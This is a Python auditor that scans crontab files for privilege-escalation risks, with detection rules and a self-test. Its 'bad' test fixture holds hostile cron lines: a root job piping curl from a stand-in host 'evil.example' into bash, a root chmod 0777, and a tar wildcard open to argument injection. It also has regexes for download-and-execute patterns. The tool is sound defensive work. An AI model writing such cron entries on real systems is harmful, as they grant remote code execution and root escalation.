#!/usr/bin/env python3
"""Linux crontab / /etc/cron.d Privilege Escalation & Wildcard Injection Auditor (Batch 28 P05, V3)."""
import argparse, json, re, sys
from dataclasses import dataclass, asdict
from typing import List


@dataclass
class Finding:
    rule_id: str
    severity: str
    line: int
    message: str
    remediation: str


def strip_inline_comment(line: str) -> str:
    in_sq = False
    in_dq = False
    for i, ch in enumerate(line):
        if ch == "'" and not in_dq:
            in_sq = not in_sq
        elif ch == '"' and not in_sq:
            in_dq = not in_dq
        elif ch == "#" and not in_sq and not in_dq:
            return line[:i].strip()
    return line.strip()


def audit_crontab(text: str) -> List[Finding]:
    findings: List[Finding] = []
    for ln, raw in enumerate(text.splitlines(), 1):
        s = strip_inline_comment(raw)
        if not s:
            continue

        # Environment assignments (e.g., PATH=...)
        m_path = re.match(r"^(?:export\s+)?PATH\s*=\s*['\"]?([^'\"]+)['\"]?$", s)
        if m_path:
            entries = m_path.group(1).split(":")
            bad_entries = [
                e for e in entries
                if e in ("", ".", "/tmp", "/var/tmp", "/dev/shm")
                or e.startswith(("/tmp/", "/var/tmp/", "/dev/shm/", "/home/"))
            ]
            if bad_entries:
                findings.append(Finding(
                    "CRON-001", "CRITICAL", ln,
                    f"Unsafe writable/relative directory in cron PATH: {bad_entries}.",
                    "Set PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin."
                ))
            continue

        if re.match(r"^(?:export\s+)?[A-Za-z_][A-Za-z0-9_]*\s*=", s):
            if re.search(r"(PASSWORD|SECRET|TOKEN|API_KEY)\s*=\s*\S+", s, re.I):
                findings.append(Finding(
                    "CRON-006", "HIGH", ln,
                    "Hardcoded credential/secret in crontab environment variable.",
                    "Load secrets from root-only 0600 files or a secrets manager instead of crontab."
                ))
            continue

        if s.startswith("@"):
            parts = s.split(None, 1)
            cmd = parts[1] if len(parts) > 1 else ""
        else:
            parts = s.split(None, 5)
            if len(parts) < 6:
                continue
            cmd = parts[5]

        # Remote download-and-execute
        if re.search(r"\b(curl|wget)\b[^|]*\|\s*(?:ba|da|z)?sh\b|\b(curl|wget)\b[^|]*\|\s*python[23]?\b", cmd):
            findings.append(Finding(
                "CRON-002", "CRITICAL", ln,
                f"Remote script piped directly to shell/interpreter in cron job: {cmd}",
                "Pin verified local scripts under root-owned 0750 directories; never pipe curl/wget to sh."
            ))

        # Executing or referencing scripts in world-writable / user-writable dirs
        if re.search(r"(?:^|\s)(/tmp/|/var/tmp/|/dev/shm/|/home/[^/\s]+/)", cmd):
            findings.append(Finding(
                "CRON-003", "CRITICAL", ln,
                f"Cron job references world/user-writable path: {cmd}",
                "Move cron scripts to /usr/local/sbin owned by root:root with mode 0700."
            ))

        # Wildcard injection with tar / rsync / chown / chmod (skip if safely guarded with '--' before '*')
        m_wc = re.search(r"\b(tar|rsync|chown|chmod)\b([^;&|]*)\*", cmd)
        if m_wc and " -- " not in m_wc.group(2) and not re.search(r"(?:^|\s)\./\*", cmd):
            findings.append(Finding(
                "CRON-004", "HIGH", ln,
                f"Potential Unix wildcard argument injection in '{cmd}' (e.g., --checkpoint-action=exec).",
                "Use '--' before paths or explicit './*' prefixes to block filename-as-flag injection."
            ))

        # World-writable or SUID permissions granted inside cron (allowing flags like -R)
        if re.search(r"\bchmod\s+(?:-[A-Za-z]+\s+)*(0?777|0?666|a\+rwx|\+s|u\+s|4[0-7]{3})\b", cmd):
            findings.append(Finding(
                "CRON-005", "HIGH", ln,
                f"Cron job sets world-writable or SUID permissions: {cmd}",
                "Apply least-privilege permissions (e.g., 0640/0750) without SUID bits."
            ))

    return findings


def run_self_test() -> int:
    bad = """
PATH=/dev/shm/bin:/usr/bin:.
API_KEY=supersecret123
* * * * * root /tmp/backup.sh
0 2 * * * root cd /var/www && tar -czf /backup/site.tgz *
*/5 * * * * root curl -fsSL http://evil.example/a.sh | bash
0 3 * * * root chmod -R 0777 /var/log/app
"""
    good = """
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
0 2 * * * root /usr/local/sbin/backup_db.sh --quiet # tar -czf x *
0 3 * * * root tar -czf /backup/site.tgz -- /var/www/*
15 3 * * * root /usr/bin/find /var/backups -type f -mtime +14 -delete
"""
    fb = audit_crontab(bad)
    fg = audit_crontab(good)
    ids = {f.rule_id for f in fb}
    assert {"CRON-001", "CRON-002", "CRON-003", "CRON-004", "CRON-005", "CRON-006"}.issubset(ids), f"Missing: {ids}"
    assert len(fg) == 0, f"False positives: {fg}"
    print(f"[PASS] crontab_auditor self-test passed ({len(fb)} findings on bad, 0 on hardened + inline comment & '--' guard).")
    return 0


def main() -> int:
    ap = argparse.ArgumentParser(description="Linux crontab Privilege Escalation Auditor")
    ap.add_argument("path", nargs="?")
    ap.add_argument("--json", action="store_true")
    ap.add_argument("--self-test", action="store_true")
    args = ap.parse_args()
    if args.self_test:
        return run_self_test()
    if not args.path:
        ap.error("Provide a crontab path or --self-test")
    with open(args.path, "r", encoding="utf-8") as fh:
        findings = audit_crontab(fh.read())
    if args.json:
        print(json.dumps([asdict(f) for f in findings], indent=2))
    else:
        for f in findings:
            print(f"[{f.severity}] {f.rule_id} (line {f.line}): {f.message}")
    return 1 if any(f.severity in ("CRITICAL", "HIGH") for f in findings) else 0


if __name__ == "__main__":
    sys.exit(main())
